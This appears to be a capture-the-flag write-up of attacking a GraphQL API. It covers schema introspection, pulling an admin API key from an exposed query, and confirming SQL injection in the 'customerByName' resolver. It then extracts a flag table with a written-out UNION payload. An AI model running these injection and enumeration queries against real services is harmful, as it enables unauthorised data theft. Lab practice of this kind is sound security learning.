![[Pasted image 20261030070219.png]]
First Reponse was this so 
The IDs were Base64-encoded GraphQL object identifiers. For example:

```
UHJvZHVjdE9iamVjdDox
         ↓
ProductObject:1
```
But since the given query does not accept any type of user-input so we did not attack it.
Then I used GraphQL introspection query to fetch data.
{
  __schema {
    queryType {
      fields {
        name
        args {
          name
          type {
            name
            kind
            ofType {
              name
            }
          }
        }
      }
    }
  }
}

Which gave me 
```
{
  "data": {
    "__schema": {
      "queryType": {
        "fields": [
          {
            "name": "node",
            "args": [
              {
                "name": "id",
                "type": {
                  "name": null,
                  "kind": "NON_NULL",
                  "ofType": {
                    "name": "ID"
                  }
                }
              }
            ]
          },
          {
            "name": "allEmployees",
            "args": []
          },
          {
            "name": "employeeByUsername",
            "args": [
              {
                "name": "username",
                "type": {
                  "name": null,
                  "kind": "NON_NULL",
                  "ofType": {
                    "name": "String"
                  }
                }
              }
            ]
          },
          {
            "name": "allProducts",
            "args": []
          },
          {
            "name": "productByName",
            "args": [
              {
                "name": "name",
                "type": {
                  "name": null,
                  "kind": "NON_NULL",
                  "ofType": {
                    "name": "String"
                  }
                }
              }
            ]
          },
          {
            "name": "activeApiKeys",
            "args": []
          },
          {
            "name": "allCustomers",
            "args": [
              {
                "name": "apiKey",
                "type": {
                  "name": null,
                  "kind": "NON_NULL",
                  "ofType": {
                    "name": "String"
                  }
                }
              }
            ]
          },
          {
            "name": "customerByName",
            "args": [
              {
                "name": "apiKey",
                "type": {
                  "name": null,
                  "kind": "NON_NULL",
                  "ofType": {
                    "name": "String"
                  }
                }
              },
              {
                "name": "lastName",
                "type": {
                  "name": null,
                  "kind": "NON_NULL",
                  "ofType": {
                    "name": "String"
                  }
                }
              }
            ]
          }
        ]
      }
    }
  }
}
```
`employeeByUsername`, `productByName`, and `customerByName` were interesting candidates because they accepted string input.

Before querying objects, we needed to know which fields GraphQL allowed us to request.
```
```
{
  __type(name: "EmployeeObject") {
    name
    fields {
      name
      type {
        name
        kind
      }
    }
  }
}

![[Pasted image 20261030070618.png]]

Meaning we got 
```
EmployeeObject
├── id
├── username
├── employeeId
└── role
```
So I will be using those to fetch data from 
```
{
  allEmployees {
    id
    username
    employeeId
    role
  }
}
```
![[Pasted image 20261030070737.png]]

```
{
  employeeByUsername(username: "21y4d'") {
    id
    username
    employeeId
    role
  }
}
```
Gave me 
{
  "data": {
    "employeeByUsername": null
  }
}
![[Pasted image 20261030070854.png]]
It also gave me same response so that means that SQL injection did not work.

Then I used
```
{
  __schema {
    queryType {
      fields {
        name
        type {
          name
          kind
          ofType {
            name
            kind
            ofType {
              name
              kind
            }
          }
        }
      }
    }
  }
}
```
We inspected the return types of the root queries:
- `activeApiKeys` returns a list of `ApiKeyObject`.
- `allCustomers` returns a list of `CustomerObject`.
- `customerByName` returns a `CustomerObject`.
### ApiKeyObject
![[Pasted image 20261030071207.png]]
## CustomerObject

![[Pasted image 20261030071432.png]]

These discoveries told us exactly what fields we could request.
## ActiveApiKey
![[Pasted image 20261030071330.png]]


## Testing Key
{
  allCustomers(apiKey: "YOUR_ADMIN_API_KEY") {
    id
    firstName
    lastName
    address
  }
}

![[Pasted image 20261030071556.png]]
This established that the admin key was accepted by `allCustomers`.

It also provided a valid last name, `Blair`, for testing the `customerByName` resolver.

We knew that the query accepted:

```
customerByName(
  apiKey: String!
  lastName: String!
)
```

We also knew that `Blair` was a valid customer last name.

We tested an apostrophe:

```
{
  customerByName(
    apiKey: "YOUR_ADMIN_API_KEY"
    lastName: "Blair'"
  ) {
    id
    firstName
    lastName
    address
  }
}
```

![[Pasted image 20261030071823.png]]
SQL confirmed


## Confirming UNION-based SQL injection
![[Pasted image 20261030071920.png]]

After confirming UNION injection, we wanted to know what other tables existed in the database.

MariaDB provides a special metadata database called `information_schema`.

It contains information about databases, tables, columns, and other database structures.

The relevant metadata table was:
information_schema.tables
![[Pasted image 20261030072028.png]]
The important discovery was the `flag` table.

{
  customerByName(
    apiKey: "YOUR_ADMIN_API_KEY"
    lastName: "x' UNION SELECT 1,GROUP_CONCAT(flag),3,4 FROM flag-- -"
  ) {
    firstName
  }
}

![[Pasted image 20261030072156.png]]
